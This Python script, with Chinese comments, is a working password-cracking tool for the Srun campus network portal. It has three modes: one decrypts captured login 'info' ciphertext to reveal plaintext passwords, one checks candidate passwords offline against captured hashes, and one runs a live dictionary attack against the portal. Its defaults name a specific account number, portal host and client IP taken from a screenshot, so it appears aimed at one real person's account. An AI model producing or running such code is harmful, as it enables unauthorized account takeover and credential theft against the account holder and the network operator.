#!/usr/bin/env python3
"""深澜（Srun）srun_portal 账号密码候选验证工具。

三种模式：
  decrypt  —— 用 challenge token 解开登录请求里的 info（{SRBX1} 密文），得到明文密码
  offline  —— 用已保存的 token 与 password 字段哈希离线校验候选密码
  online   —— 连接门户逐条尝试候选密码（单线程、带间隔，遇锁定或验证码立即停止）
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

B64_ALPHA = "LVoJPiCN2R8G90yg+hmFHuacZ1OWMnrsSTXkYpUq/3dlbfKwv6xztjI7DeBE45QA"
B64_STD = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
MASK = 0xFFFFFFFF
DELTA = 0x9E3779B9
AUTH_ERRORS = ("password_error", "username_error")
DIRECT_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def srun_b64(data: bytes) -> str:
    return base64.b64encode(data).decode("ascii").translate(str.maketrans(B64_STD, B64_ALPHA))


def srun_unb64(text: str) -> bytes:
    return base64.b64decode(text.strip().translate(str.maketrans(B64_ALPHA, B64_STD)))


def pack_words(text: str, with_len: bool) -> list[int]:
    codes = [ord(ch) & 0xFFFF for ch in text]
    words = []
    for i in range(0, len(codes), 4):
        chunk = codes[i : i + 4] + [0] * 4
        words.append(chunk[0] | chunk[1] << 8 | chunk[2] << 16 | chunk[3] << 24)
    if with_len:
        words.append(len(codes))
    return words


def unpack_words(words: list[int]) -> bytes:
    out = bytearray()
    for word in words:
        out += bytes((word & 0xFF, word >> 8 & 0xFF, word >> 16 & 0xFF, word >> 24 & 0xFF))
    return bytes(out)


def xxtea_encrypt(text: str, key: str) -> bytes:
    v = pack_words(text, True)
    k = pack_words(key, False)
    k += [0] * max(0, 4 - len(k))
    if len(v) < 2:
        v += [0] * (2 - len(v))
    n = len(v) - 1
    q = 6 + 52 // (n + 1)
    z, y, d = v[n], v[0], 0
    while q > 0:
        q -= 1
        d = (d + DELTA) & MASK
        e = (d >> 2) & 3
        for p in range(n):
            y = v[p + 1]
            m = (z >> 5) ^ ((y << 2) & MASK)
            m = (m + (((y >> 3) ^ ((z << 4) & MASK)) ^ (d ^ y))) & MASK
            m = (m + (k[(p & 3) ^ e] ^ z)) & MASK
            z = v[p] = (v[p] + m) & MASK
        y = v[0]
        m = (z >> 5) ^ ((y << 2) & MASK)
        m = (m + (((y >> 3) ^ ((z << 4) & MASK)) ^ (d ^ y))) & MASK
        m = (m + (k[(n & 3) ^ e] ^ z)) & MASK
        z = v[n] = (v[n] + m) & MASK
    return unpack_words(v)


def xxtea_decrypt(data: bytes, key: str) -> bytes:
    v = [int.from_bytes(data[i : i + 4], "little") for i in range(0, len(data), 4)]
    k = pack_words(key, False)
    k += [0] * max(0, 4 - len(k))
    n = len(v) - 1
    d = ((6 + 52 // (n + 1)) * DELTA) & MASK
    y = v[0]
    while d:
        e = (d >> 2) & 3
        for p in range(n, 0, -1):
            z = v[p - 1]
            m = (z >> 5) ^ ((y << 2) & MASK)
            m = (m + (((y >> 3) ^ ((z << 4) & MASK)) ^ (d ^ y))) & MASK
            m = (m + (k[(p & 3) ^ e] ^ z)) & MASK
            y = v[p] = (v[p] - m) & MASK
        z = v[n]
        m = (z >> 5) ^ ((y << 2) & MASK)
        m = (m + (((y >> 3) ^ ((z << 4) & MASK)) ^ (d ^ y))) & MASK
        m = (m + (k[e] ^ z)) & MASK
        y = v[0] = (v[0] - m) & MASK
        d = (d - DELTA) & MASK
    raw = unpack_words(v)
    declared = int.from_bytes(raw[-4:], "little")
    if declared > len(raw) - 4:
        return raw
    return raw[:declared]


def password_hash(password: str, token: str, algo: str) -> str:
    if algo == "concat":
        return hashlib.md5((password + token).encode()).hexdigest()
    return hmac.new(token.encode(), password.encode(), hashlib.md5).hexdigest()


def load_candidates(path: str):
    stream = sys.stdin if path == "-" else open(path, encoding="utf-8", errors="replace")
    with stream:
        for line in stream:
            candidate = line.rstrip("\r\n")
            if candidate:
                yield candidate


def parse_jsonp(text: str) -> dict:
    text = text.strip()
    if not text.startswith("{"):
        match = re.match(r"^[\w$.]+\(", text)
        end = text.rfind(")")
        if match and end > match.end():
            text = text[match.end() : end]
    data = json.loads(text)
    if not isinstance(data, dict):
        raise ValueError("response is not a JSON object")
    return data


def request_jsonp(url: str, params: dict, timeout: float, method: str) -> dict:
    body = urllib.parse.urlencode(params).encode()
    headers = {
        "User-Agent": "Mozilla/5.0",
        "Referer": url.split("/cgi-bin/")[0] + "/",
    }
    if method == "POST":
        headers["Content-Type"] = "application/x-www-form-urlencoded; charset=UTF-8"
        req = urllib.request.Request(url, data=body, headers=headers)
    else:
        req = urllib.request.Request(url + "?" + body.decode(), headers=headers)
    with DIRECT_OPENER.open(req, timeout=timeout) as resp:
        return parse_jsonp(resp.read().decode("utf-8", "replace"))


def cmd_decrypt(args: argparse.Namespace) -> int:
    info = args.info.strip()
    if info.startswith("{SRBX1}"):
        info = info[len("{SRBX1}") :]
    text = xxtea_decrypt(srun_unb64(info), args.token).decode("utf-8", "replace")
    data = json.loads(text)
    print(json.dumps(data, ensure_ascii=False, indent=2))
    return 0


def cmd_offline(args: argparse.Namespace) -> int:
    target = args.hmd5.strip().lower()
    if target.startswith("{md5}"):
        target = target[5:]
    tested = 0
    for password in load_candidates(args.dict):
        tested += 1
        if password_hash(password, args.token, args.algo) == target:
            print(f"命中（第 {tested} 条）: {password}")
            return 0
    print(f"完成 {tested} 条，未命中")
    return 1


def fetch_challenge(args: argparse.Namespace, base: str) -> dict:
    params = {
        "callback": "cb",
        "username": args.user,
        "ip": args.ip,
        "_": int(time.time() * 1000),
    }
    return request_jsonp(base + args.challenge_path, params, args.timeout, args.method)


def attempt_login(args: argparse.Namespace, base: str, password: str, challenge: dict) -> dict:
    token = challenge["challenge"]
    ip = challenge.get("client_ip") or args.ip
    info_json = json.dumps(
        {
            "username": args.user,
            "password": password,
            "ip": ip,
            "acid": args.ac_id,
            "enc_ver": "srun_bx1",
        },
        separators=(",", ":"),
    )
    info = "{SRBX1}" + srun_b64(xxtea_encrypt(info_json, token))
    hmd5 = password_hash(password, token, args.algo)
    n, t = 200, 1
    chksum = hashlib.sha1(
        (
            token + args.user + token + hmd5 + token + args.ac_id + token + ip
            + token + str(n) + token + str(t) + token + info
        ).encode()
    ).hexdigest()
    params = {
        "callback": "cb",
        "action": "login",
        "username": args.user,
        "password": "{MD5}" + hmd5,
        "os": "Windows NT",
        "name": "Windows",
        "double_stack": 0,
        "chksum": chksum,
        "info": info,
        "ac_id": args.ac_id,
        "ip": ip,
        "n": n,
        "type": t,
    }
    return request_jsonp(base + args.login_path, params, args.timeout, args.method)


def cmd_online(args: argparse.Namespace) -> int:
    base = f"{args.scheme}://{args.host}"
    tested = 0
    for password in load_candidates(args.dict):
        if args.max_attempts and tested >= args.max_attempts:
            print(f"达到上限 {args.max_attempts} 条，停止")
            return 0
        try:
            challenge = fetch_challenge(args, base)
            if challenge.get("error") != "ok" or not challenge.get("challenge"):
                print("获取 challenge 失败，停止:", json.dumps(challenge, ensure_ascii=False))
                return 1
            resp = attempt_login(args, base, password, challenge)
        except (urllib.error.URLError, OSError, ValueError, json.JSONDecodeError) as exc:
            print("请求失败，停止:", exc)
            return 1
        tested += 1
        err = resp.get("error", "")
        print(f"[{tested}] {password!r} error={err!r} msg={resp.get('error_msg', '')!r}", flush=True)
        if err == "ok" or resp.get("suc_msg") == "ip_already_online_error":
            print("命中:", password)
            return 0
        if err not in AUTH_ERRORS:
            print("响应变化，停止:", json.dumps(resp, ensure_ascii=False))
            return 0
        if args.max_attempts and tested >= args.max_attempts:
            print(f"达到上限 {args.max_attempts} 条，停止")
            return 0
        time.sleep(args.delay)
    return 1


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="深澜 srun_portal 密码候选验证工具")
    sub = parser.add_subparsers(dest="command", required=True)

    dec = sub.add_parser("decrypt", help="用 token 解开 info 字段，输出明文 JSON")
    dec.add_argument("--token", required=True, help="get_challenge 返回的 challenge")
    dec.add_argument("--info", required=True, help="登录请求里的 info 字段，可带 {SRBX1} 前缀")
    dec.set_defaults(func=cmd_decrypt)

    off = sub.add_parser("offline", help="用 token 与 hmd5 离线校验候选字典")
    off.add_argument("--token", required=True, help="登录请求对应的 challenge")
    off.add_argument("--hmd5", required=True, help="password 字段去掉 {MD5} 前缀后的值")
    off.add_argument("--algo", choices=("hmac", "concat"), default="hmac",
                     help="hmd5 算法：hmac=HMAC-MD5(token, password)，concat=md5(password+token)")
    off.add_argument("--dict", required=True, help="候选字典路径，- 表示标准输入")
    off.set_defaults(func=cmd_offline)

    on = sub.add_parser("online", help="向门户逐条提交候选（单线程带间隔）")
    on.add_argument("--host", default="10.8.8.8", help="门户主机，默认 10.8.8.8")
    on.add_argument("--scheme", choices=("http", "https"), default="http")
    on.add_argument("--user", default="40384", help="账号，默认 40384")
    on.add_argument("--ip", default="10.143.68.126", help="wlanuserip，默认取截图里的 10.143.68.126")
    on.add_argument("--ac-id", default="5", help="ac_id，默认 5")
    on.add_argument("--algo", choices=("hmac", "concat"), default="hmac")
    on.add_argument("--dict", required=True, help="候选字典路径，- 表示标准输入")
    on.add_argument("--delay", type=float, default=2.5, help="每个候选之间的间隔秒数")
    on.add_argument("--timeout", type=float, default=8.0, help="单次请求超时秒数")
    on.add_argument("--method", choices=("GET", "POST"), default="GET", help="以抓包看到的请求方法为准")
    on.add_argument("--challenge-path", default="/cgi-bin/get_challenge")
    on.add_argument("--login-path", default="/cgi-bin/srun_portal")
    on.add_argument("--max-attempts", type=int, default=0, help="最多尝试条数，0 表示不限")
    on.set_defaults(func=cmd_online)
    return parser


def main(argv=None) -> int:
    args = build_parser().parse_args(argv)
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
